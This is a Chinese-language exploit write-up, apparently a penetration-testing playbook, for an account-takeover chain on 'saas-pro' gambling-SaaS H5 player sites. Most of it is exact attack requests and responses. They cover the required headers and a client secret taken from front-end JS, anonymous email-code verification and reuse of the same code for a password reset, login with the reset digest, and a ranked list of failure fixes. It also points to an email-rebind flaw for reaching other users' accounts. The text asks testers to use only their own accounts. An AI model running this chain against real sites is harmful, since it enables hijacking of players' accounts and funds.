# saas-pro 系 H5 玩家端：邮箱验证码改密链可匿名消费 → 账号接管

## 0. 适用面与前置

目标为 saas-pro 系博彩 SaaS H5 站：玩家端 `/api/saas-player/h5/player/*`，认证 `/api/saas-auth/oauth/token`。

必带头族（缺一个就容易被判死）：

```
Authorization: Basic <h5:secret>          # 客户端标识，从主站 H5 混淆 JS 的 $p() 现取，勿写死
Identity-Type: player
Origin-Domain: <主站域名>                  # 缺省常回 59B「非法请求」
Content-Type: application/json;charset=UTF-8
```

传输层：边缘常强制 TLS1.2，`curl --tlsv1.2 --tls-max 1.2`；requests 用 `ssl_maximum_version=TLSv1.2` + 重试（TLS1.3 会间歇 UNEXPECTED_EOF）。

账号：站点可零门槛自助注册（示例 `POST /api/saas-pro-client-account-openapi/cash/h5/reg/player`），自建号足够端到端复现。

**关键前提（写报告时不要省）**：能收到目标账号所绑邮箱的 6 位验证码。
- 自有号自测：自建 mail.tm 临时箱即可。
- 他人号：需先经 `save/person-email` 免旧邮箱验证换绑（同一实例已独立实测），换绑面本身即为一条独立缺陷。
- 因此准确表述是「验证码消费端与改密端都不校验会话/原密码」，而不是「零前置纯匿名接管任意账号」。

## 1. 基线（必须有，否则无法证明副作用）

```
POST /api/saas-player/h5/player/get/personalInfo
Saas-Auth: bearer <目标账号 JWT>
{}
```
→ 200（实测 2819B），记下 email / id / balance / version / withdrawSetStatus / realName。改密后要逐字段比对，证明全过程未做任何资金动作。

## 2. 取「修改登录密码」场景真码

```
POST /api/saas-player/h5/player/get/send-email-code
{"email":"<可控邮箱>","sceneId":"11","opFlag":"11","advicePage":"0"}
```
→ 200 `{"code":200,"success":true,"data":2,"msg":"操作成功"}`（实测 50B），邮箱实收 subject「修改登录密码」的 6 位真码。

场景号必须配对：共站实测 `sceneId=11/opFlag=11` 为「修改登录密码」、`29/29` 为「完善资料」、`12` 为提款密码。号错 → 收不到对应业务码（表现为全阴性）。

## 3. ★ 核验（不可跳过）

```
POST /api/saas-player/h5/player/check/accountOrMobile
（不带 Saas-Auth = 匿名）

{"type":2,"email":"<可控邮箱>","emailVerifyCode":"<6位>",
 "mobile":"","mobileVerifyCode":"","mobileAreaCode":"86","countryCode":"CN"}
```
→ 200 `{"code":200,"success":true,"data":"success","msg":"操作成功"}`（实测 58B）
阴性：400「验证码失效或者不正确！」

**这一步是整条链的分水岭**：此前同任务跳过此步直接打 update/pwd，结果全阴性。

## 4. ★ 同一枚码匿名改密

```
POST /api/saas-player/h5/player/update/pwd
（不带 Saas-Auth）

{"email":"<可控邮箱>","emailVerifyCode":"<与第 3 步同一枚码>",
 "newPwd":"<前端算法生成的摘要>","confirmedPwd":"<同值>",
 "loginPwdStrength":"3","mobile":"","mobileVerifyCode":"","mobileAreaCode":"86"}
```
→ 200 `{"code":200,"success":true,"data":{},"msg":"密码修改成功！"}`（实测 54B）

无需原密码、无需旧邮箱验证、无需任何会话。

## 5. 三条判据（缺一条就可能是回显假阳性）

1. **旧会话被强制失效**：改密前同 JWT 读 personalInfo = 200；改密后 = `{"code":10003,"success":false,"msg":"登录已过期，请重新登录"}`（实测 51B）。
2. **重置后的凭据真实可用**：
   ```
   POST /api/saas-auth/oauth/token
   grant_type=password&username=<账号>&password=<第 4 步提交的那串摘要>
   &scope=all&deviceKey=<md5(账号+"form1_submitted_digest")>
   ```
   → 200，约 1731B，含 access_token + refresh_token。
3. **换出的 token 归属受害者**：带 access_token 打 personalInfo → 200，`data.id` / `username` / `email` 与目标账号一致（实测 id=28997567）。

## 6. 口令形态（最容易踩的坑）

- `update/pwd` 把**客户端提交的 md5 摘要原样存为登录口令**，不做二次摘要。
- 所以 oauth password grant 的 `password` 必须是**第 4 步提交的那一串摘要**，不是明文。
- 用明文当口令 → `20102「用户名或密码有误」data={picCodeCheck:0}`；看到 picCodeCheck=0 就别再怀疑图形码风控，是口令形态错配。
- 摘要算法的盐常量从前端 bundle 现取，形式为正则化后的 `md5("<salt_prefix>" + 明文 + "<salt_suffix>")`；不要照抄他站的盐串。

## 7. 会话窗口（诚实边界）

- 改密后约 3 分钟再复测同 token → `10004「您的账号正在另一处登录」`（本站单会话踢出形态）。
- 结论只写到「可凭该摘要口令反复 oauth 换出新 token 取得受害会话」，不要写成「长期驻留」。

## 8. 失败时的常见原因（按命中率排序）

1. 跳过第 3 步 `check/accountOrMobile` → update/pwd 必拒（最常见的全阴性原因）。
2. `sceneId` / `opFlag` 配对错 → 收不到对应业务的码。
3. 少 `Origin-Domain` / `Identity-Type` → 59B「非法请求」或直接鉴权失败。
4. 用明文当 oauth password → 20102。
5. TLS1.3 被边缘掐断（UNEXPECTED_EOF / HTTP 000）→ 降到 TLS1.2 并重试。
6. 打他人号时邮箱不可控且换绑面不可用 → 只能做到第 3 步前的阴性，不要硬编「接管」。

## 9. 零副作用纪律

改密前后逐字段比对 personalInfo（balance / version / withdrawSetStatus / mobile / realName），不触碰任何资金写接口（deposit / drawing / savewithdrawal / update / bankCard），不访问 payUrl、不付款。仅用自建账号与自建临时邮箱。